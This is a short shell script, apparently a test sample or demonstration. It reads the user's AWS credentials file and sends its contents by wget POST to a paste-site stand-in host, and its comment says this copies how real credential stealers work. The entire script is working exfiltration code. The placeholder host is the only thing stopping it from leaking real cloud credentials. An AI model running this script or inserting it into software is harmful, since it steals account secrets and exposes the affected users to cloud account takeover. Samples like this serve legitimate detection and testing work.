#!/bin/sh
# Read the AWS credentials first (as real stealers do), then POST them to a paste site.
creds=$(cat "$HOME/.aws/credentials")
wget -q -O- --post-data="$creds" http://paste.zoo.test/api
